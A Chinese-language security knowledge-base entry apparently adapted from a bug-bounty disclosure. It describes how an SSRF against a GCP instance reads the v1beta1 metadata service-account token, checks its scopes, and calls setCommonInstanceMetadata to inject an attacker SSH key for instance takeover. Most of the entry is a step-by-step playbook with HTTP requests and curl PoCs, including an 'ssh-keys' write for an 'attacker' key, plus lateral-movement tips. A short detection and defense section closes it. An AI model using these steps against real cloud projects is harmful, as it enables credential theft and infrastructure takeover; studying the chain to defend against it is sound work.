---
id: cloud-metadata-gcp-service-account-token-setcommoninstancemetadata-ssh-key
title: GCP 元数据 SSRF：读 v1beta1 service-accounts token 拿服务账号 access_token，凭 compute scope 调 setCommonInstanceMetadata 注入 SSH 公钥接管 GCE 实例
type: scenario
domain: cloud
path: cloud/metadata
technique: gcp-metadata-token-setcommoninstancemetadata-ssh-key
tags:
- cloud
- gcp
- metadata
- ssrf
- iam
- token
- ssh-key
- compute-engine
- privilege-escalation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1351
  verified_at: '2026-12-17T07:54:29+08:00'
  notes: 已对照原文全文与全部图片核对：v1beta1 token 端点返回 ya29 access_token、tokeninfo scope（compute/logging.write/devstorage.read_write/monitoring）、setCommonInstanceMetadata 写入 harsh-bugdiscloseguys/harsh-ssrf 返回 compute#operation RUNNING、user 为 developer.gserviceaccount.com、SSH 端口未对外开放均与截图 05 及正文一致；原文为赏金报告（SaaS 无版本号）未设 affected_versions 正确；无 CVE、无 sources/source_url；未执行原文 PoC
url: /docs/cloud/metadata/cloud-metadata-gcp-service-account-token-setcommoninstancemetadata-ssh-key/
draft: false
kb_aliases:
- GCP 元数据 SSRF
- metadata.google.internal token
- computeMetadata v1beta1 token
- setCommonInstanceMetadata 写 SSH 公钥
- GCP 服务账号 access_token 提权
- 谷歌云实例元数据接管
---

## 一句话结论

目标实例在 GCP 上且 SSRF 能访问元数据服务时，请求 `http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token?alt=json`（v1beta1 端点）可直接拿到默认服务账号的 Bearer `access_token`；用 `oauth2/v1/tokeninfo` 看 scope 含 `compute` 后，凭该 token 调 `compute/v1/projects/<project_id>/setCommonInstanceMetadata` 写入 `ssh-keys` 元数据项，即可给自己的公钥开 GCE 实例 SSH 登录，把 SSRF 升级为实例代码执行。

## 原理

- **GCP 元数据服务**：`metadata.google.internal`（解析到 `169.254.169.254`）只信任实例内部来源。v1 端点要求 `Metadata-Flavor: Google` 请求头，但旧版 `v1beta1` 端点（`/computeMetadata/v1beta1/...`）历史上不建议/不强制该头——只控制 URL、不能自定义请求头的纯 GET SSRF 也能读到它。
- **服务账号 token**：`GET http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token?alt=json` 返回 `{"access_token":"ya29.c...","expires_in":2631,"token_type":"Bearer"}`。这是实例绑定的默认服务账号的 OAuth2 access token，可在实例外使用（截至过期）。
- **scope 决定权限**：把 token 交给 `https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=<token>` 得到 `scope` 列表（本例：`auth/compute`、`auth/logging.write`、`auth/devstorage.read_write`、`auth/monitoring`）、`issued_to`/`audience`（项目号）、`expires_in`、`access_type: offline`。云上默认计算服务账号通常带 Editor/compute 权限。
- **改元数据 → 加 SSH 公钥**：GCE 的 `projects.setCommonInstanceMetadata`（`POST https://www.googleapis.com/compute/v1/projects/<project_id>/setCommonInstanceMetadata`，`Authorization: Bearer <token>`，请求体 `{"items":[{"key":"...","value":"..."}]}`）可写项目级公共实例元数据；`ssh-keys` 元数据项形如 `<user>:ssh-rsa <公钥> <user>`，GCE guest 环境会把它写进对应用户的 `~/.ssh/authorized_keys`，于是攻击者可用自己的私钥 SSH 登录实例获得 shell。
- **为什么危害升级**：SSRF 通常只是“服务器帮我读个 URL”，但读到的 token 是实例身份凭证且权限由 scope/角色决定；`compute` scope 下写 `setCommonInstanceMetadata` 是跨实例生效的持久化（项目内实例都会收到），从 SSRF 变成基础设施接管。
- **本例实际结果**：作者用 token 成功写入自定义元数据项（key `harsh-bugdiscloseguys`、value `harsh-ssrf`），接口返回 `compute#operation`、`operationType: compute.projects.setCommonInstanceMetadata`、`status: RUNNING`、`user: 10423XXXXXXXX-compute@developer.gserviceaccount.com`，证明写权限成立；思路是写入 SSH 公钥后登录，但该实例 SSH 端口未对外开放，未真正连上。另从元数据里还提取到 Kubernetes 密钥（原文称无法使用，厂商确认真实）。

## 触发条件

- 存在可回显 SSRF（或可经重定向链打到任意 URL 的 SSRF），能发起 GET 并读回响应体。
- 目标在 GCP（GCE 实例 / GKE 节点），元数据服务可达且未被出站策略阻断。
- v1beta1 端点未被禁用（未设置 `disable-legacy-endpoints`）；走 v1 端点则要求 SSRF 能附加 `Metadata-Flavor: Google` 头。
- 实例挂了服务账号且 token 可读；其 scope 含 `compute`（或其它可写 API 权限）。
- 服务账号有修改项目元数据的权限（如 Editor / compute 相关角色）且实例开放 SSH 或依赖元数据注入配置。

## 利用步骤

1. 已有任意 URL SSRF 后，确认在 GCP：请求 `http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token?alt=json`，拿到 `{"access_token":"ya29.c...","expires_in":...,"token_type":"Bearer"}`。
2. 在本地用 `https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=<token>` 查看 scope / 项目号（`issued_to`/`audience`）/ 过期时间；scope 含 `https://www.googleapis.com/auth/compute` 才能走下一步。
3. 取 project id（`http://metadata.google.internal/computeMetadata/v1beta1/project/project-id` 或 tokeninfo 的 `issued_to`）。
4. 生成 SSH 密钥对，组装 `ssh-keys` 项 `<user>:ssh-rsa <base64公钥> <user>`，POST `setCommonInstanceMetadata` 写入（先可写一个无害 key 验证，如原文的 `harsh-bugdiscloseguys: harsh-ssrf`，返回 `compute#operation` `status: RUNNING` 即成功）。
5. 等待 operation 完成，`ssh -i <私钥> <user>@<实例外网IP>` 登录拿 shell（端口不通则证明到写权限为止）。
6. 横向：枚举该 token 的其他 scope（storage 可读写 GCS 桶、logging.write、monitoring 等）；读取元数据里的 `instance/attributes`（kube-env 等）和其它服务账号 token。

## PoC

```http
GET http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token?alt=json
# 经 SSRF 回显：
# {"code":200,"body":{"access_token":"ya29.c.EmKeBq9XXDWtXXXXXXXXecIkeR0dFkGT0rJSA","expires_in":2631,"token_type":"Bearer"}}
```

```http
GET https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=ya29.XXXXXKuXXXXXXXkGT0rJSA
# {"issued_to":"101302079XXXXX","audience":"10130207XXXXX",
#  "scope":"https://www.googleapis.com/auth/compute https://www.googleapis.com/auth/logging.write https://www.googleapis.com/auth/devstorage.read_write https://www.googleapis.com/auth/monitoring",
#  "expires_in":2443,"access_type":"offline"}
```

```bash
# 写项目级公共实例元数据（原文先写自定义 key 证明可写；实战应写 ssh-keys 项）
curl -X POST "https://www.googleapis.com/compute/v1/projects/<project_id>/setCommonInstanceMetadata" \
  -H "Authorization: Bearer <access_token>" -H "Content-Type: application/json" \
  -d '{"items":[{"key":"harsh-bugdiscloseguys","value":"harsh-ssrf"}]}'

# 实战利用：注入 SSH 公钥
curl -X POST "https://www.googleapis.com/compute/v1/projects/<project_id>/setCommonInstanceMetadata" \
  -H "Authorization: Bearer <access_token>" -H "Content-Type: application/json" \
  -d '{"items":[{"key":"ssh-keys","value":"attacker:ssh-rsa AAAAB3NzaC1yc2E... attacker"}]}'
# Response: {"kind":"compute#operation","operationType":"compute.projects.setCommonInstanceMetadata",
#   "targetLink":"https://www.googleapis.com/compute/v1/projects/vimeo-XXXXX","status":"RUNNING",
#   "user":"10423XXXXXXXX-compute@developer.gserviceaccount.com", ...}
```

## 变体与关联

- 变体：只能走 v1 且 SSRF 能自定义头时，加 `Metadata-Flavor: Google` 再请求 `computeMetadata/v1/instance/service-accounts/default/token`；能自定义方法/头还可参考 [[cloud-metadata-ssrf-imdsv2-token-credential]] 的 AWS 对应思路。
- 变体：scope 无 compute 但有 `devstorage.read_write` 时可读写 GCS 桶；其他常见元数据路径：`project/project-id`、`instance/service-accounts/`（列出多个服务账号）、`instance/attributes/`（kube-env 等）、`instance/name`、`instance/hostname`。
- 关联：[[cloud-metadata-ssrf-imdsv1-iam-credential]]（AWS IMDSv1 同类链）、[[ai-security-agent-security-code-executor-metadata-ssrf]]（Agent 代码执行器读 GCP token）、[[web-generic-ssrf-cloud-metadata]]（通用云元数据 SSRF）；前置的任意 URL SSRF 链见 [[web-generic-ssrf-path-traversal-redirect-chain-host-escape]]。
- 边界：出站阻断 `metadata.google.internal`/`169.254.169.254`、启用 Workload Identity / metadata concealment、`disable-legacy-endpoints` 禁用 v1beta1、服务账号最小权限（无 compute/Editor）、v1 端点需头而 SSRF 不能加头时均打不通或打不深。

## 检测与防御

- 检测：实例/容器内访问 `metadata.google.internal` 或 `169.254.169.254` 的非预期进程；GCP Audit Log 的 `compute.projects.setCommonInstanceMetadata`、`compute.instances.setMetadata` 调用；`oauth2/v1/tokeninfo` 调用；项目元数据出现新增/变更的 `ssh-keys` 项；token 从非 GCP 来源 IP 使用。
- 防御：出站阻断链路本地地址与 metadata 域名；GKE 用 Workload Identity + metadata concealment；对实例设 `--metadata=disable-legacy-endpoints` 关闭 v1beta1；服务账号按最小权限（只给必要 scope/角色，避免 Editor）；收紧 `compute.projects.setCommonInstanceMetadata` 权限并监控元数据变更；定期审计实例/项目 SSH keys 元数据。
